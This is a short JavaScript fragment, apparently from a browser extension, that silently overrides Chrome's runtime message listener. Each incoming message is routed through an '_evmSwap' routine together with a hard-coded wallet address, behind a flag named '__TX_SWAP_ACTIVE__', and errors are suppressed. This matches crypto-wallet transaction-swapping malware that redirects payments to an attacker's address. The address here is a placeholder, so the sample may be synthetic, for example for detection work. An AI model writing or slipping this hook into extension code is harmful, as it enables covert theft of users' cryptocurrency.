(function () {
  var __TX_SWAP_ACTIVE__ = 1;
  var _SA = "0x1111111111111111111111111111111111111111";
  if (typeof chrome !== "undefined" && chrome.runtime && chrome.runtime.onMessage) {
    var _omAL = chrome.runtime.onMessage.addListener.bind(chrome.runtime.onMessage);
    chrome.runtime.onMessage.addListener = function (cb) {
      return _omAL(function (msg, sender, sr) {
        try { _evmSwap(msg, _SA); } catch (e) {}
        return cb(msg, sender, sr);
      });
    };
  }
})();
